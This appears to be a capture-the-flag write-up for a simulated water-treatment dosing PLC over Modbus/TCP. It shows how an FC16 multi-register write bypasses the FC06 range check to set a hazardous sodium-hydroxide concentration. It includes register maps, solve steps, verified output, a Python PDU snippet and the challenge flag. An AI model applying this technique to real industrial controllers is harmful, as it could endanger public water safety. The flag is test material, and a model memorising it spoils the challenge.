# OT#001 — WTP-1 Dosing Station (Water-Treatment-Modbus)

## Category
OT / ICS — Modbus/TCP (unauthenticated industrial control)

Target: `169.58.126.107:6000` — real Modbus/TCP wire format (MBAP + PDU), unit ID ignored, no auth by design.

## Summary

The dosing PLC enforces an engineering range of `0..200 ppm` on the sodium-hydroxide
setpoint register **only in `FC06` (Write Single Register)**. `FC16` (Write Multiple
Registers) performs no range validation, so a two-register block starting at register 0
writes an arbitrary setpoint (`11100 ppm`, the Oldsmar value). The simulated loop then
ramps the measured concentration toward that setpoint; once the process has actually
reached and held the hazardous concentration, the status block at registers `100..118`
unmasks the flag (stored there from the start as inert, masked data — exactly as the
briefing describes).

Nothing memory-corrupts and no credentials exist — the protocol simply lets any network
peer write whatever it wants.

## Reconnaissance / register map (discovered)

| Register | Meaning | Observed behaviour |
|---|---|---|
| 0 | NaOH dosing setpoint (ppm) | FC06 accepts `0..200`, returns exception `03` above; FC16 does **not** validate |
| 1 | Measured NaOH concentration (ppm) | ramps toward the setpoint once the loop is running |
| 2 | Pump running | `1` while dosing |
| 3 | Controller mode | `1` |
| 100–118 | Status/flag block | all zero until hazardous state is sustained, then ASCII pairs |

Notes:
- Only `FC03` (Read Holding Registers) is implemented; `FC01/02/04/43` return exception `01`.
- Address space is `0..255`; `256+` returns exception `02`.
- **Process state is per-TCP-connection.** A new connection starts from a clean slate
  (setpoint 0, measured 0), which is why stateless one-request-per-socket probing shows
  all zeros — a single persistent socket is required to observe the ramp.
- `FC06 reg 0 = 500` → exception `03`; `FC16 start=0, count=2, [11100, 0]` → normal ACK
  and register 0 reads back `11100`.

## Steps

1. Connect to `169.58.126.107:6000` and hold **one** persistent Modbus/TCP socket.
2. Read registers `0..5` → `[0,0,0,1,0,0]` (mode = 1, pump idle).
3. Confirm the FC06 range guard: `FC06 reg0 = 11100` → exception `03` (ILLEGAL DATA VALUE).
4. Bypass the guard with a multi-register write: `FC16 start=0 count=2 [11100, 0]`.
5. Poll registers `0..3` and `100..131` on the same socket. Measured ppm ramps
   (~8,000 → 11,100 over ~5 s); at that point registers `100..118` become non-zero.
6. Decode registers `100..118` as big-endian ASCII pairs, NUL-terminated:
   `43 54 46 7B …` → `CTF{a95d4db0158d93bbe8d3290b503e7437}`.

Decoded block:
```
CTF{a95d4db0158d93bbe8d3290b503e7437}\x00
```

## Reproduce

```bash
python3 OT/ot001/solve_verified.py            # defaults to 169.58.126.107:6000
python3 OT/ot001/solve_verified.py <host> <port>
```

Verified output (fresh connection, 2026-10-29):

```
[*] connected to 169.58.126.107:6000
[*] registers 0..5 at connect: [0, 0, 0, 1, 0, 0]
[*] FC06 range check blocked the setpoint (FC06 rejected: exception 3) -- as expected
[+] FC16 wrote setpoint=11100 ppm to register 0 (range check bypassed)
[+] hazard sustained: setpoint=11100 measured=11090 ppm
[+] FLAG: CTF{a95d4db0158d93bbe8d3290b503e7437}
```

Minimal one-liner equivalent (single persistent socket required):

```python
# FC16 bypass: write 2 registers starting at 0 -> skips FC06's 0..200 range check
pdu = bytes([16]) + struct.pack(">HHB", 0, 2, 4) + struct.pack(">HH", 11100, 0)
# then poll FC03 reg 100..118 until b"CTF{" appears
```

## Flag
`CTF{a95d4db0158d93bbe8d3290b503e7437}`
